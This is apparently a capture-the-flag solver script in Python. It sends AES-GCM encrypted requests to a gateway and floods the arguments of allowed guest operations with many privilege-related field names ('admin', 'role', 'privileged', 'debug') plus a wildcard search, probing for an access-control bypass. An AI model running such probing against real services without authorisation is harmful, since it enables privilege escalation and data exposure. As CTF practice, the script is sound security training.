#!/usr/bin/env python3
"""All-candidate-fields-in-args shotguns on allowed guest ops (status/search/ping)."""
import sys, json, os, base64, time
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw

def call_pt(g, pt_bytes):
    g.seq += 1
    seq = g.seq; iv = os.urandom(12)
    out = g.key.encrypt(iv, pt_bytes, g.aad(seq))
    env = {"sid": g.sid, "seq": seq, "iv": gw.b64e(iv), "ct": gw.b64e(out[:-16]), "tag": gw.b64e(out[-16:])}
    st, hd, body = g.gateway_raw(env)
    if st != 200:
        return st, body.decode(errors="replace")[:200]
    j = json.loads(body)
    if "error" in j:
        return st, json.dumps(j)
    buf = base64.b64decode(j["ct"]) + base64.b64decode(j["tag"])
    return st, g.key.decrypt(base64.b64decode(j["iv"]), buf, g.aad(j["seq"]))[:600]

def main():
    fields = set(json.load(open('/home/thinh/ctf/bypassctf/scratch/73/exchange_field_cands.json')))
    fields.update(["channel","role","scope","access","level","typ","type","as","operator","mode","view",
                   "detail","full","verbose","debug","raw","all","include","fields","show","legacy",
                   "archive","admin","privileged","elevated","channel_id","role_id","q","query"])
    print("fields", len(fields), flush=True)
    g = gw.Gateway(); g.boot()
    st, base = call_pt(g, b'{"op":"status","args":{}}')
    base = base.decode() if isinstance(base, bytes) else base
    print("baseline status len", len(base), base[:120], flush=True)
    time.sleep(0.5)
    for tag, val in [("operator", "operator"), ("true", True), ("oa", "oa"), ("full", "full")]:
        args = {f: val for f in fields}
        pt = json.dumps({"op": "status", "args": args}, separators=(",", ":")).encode()
        st, r = call_pt(g, pt)
        r = r.decode() if isinstance(r, bytes) else r
        same = (r == base)
        print("STATUS", tag, "=>", st, "same_as_base", same, r[:200], flush=True)
        time.sleep(0.8)
    for tag, val in [("operator", "operator"), ("true", True)]:
        args = {f: val for f in fields}
        args["q"] = "%"
        pt = json.dumps({"op": "search", "args": args}, separators=(",", ":")).encode()
        st, r = call_pt(g, pt)
        r = r.decode() if isinstance(r, bytes) else r
        print("SEARCH", tag, "=>", st, r[:200], flush=True)
        time.sleep(0.8)
    print("DONE", flush=True)

if __name__ == '__main__':
    main()
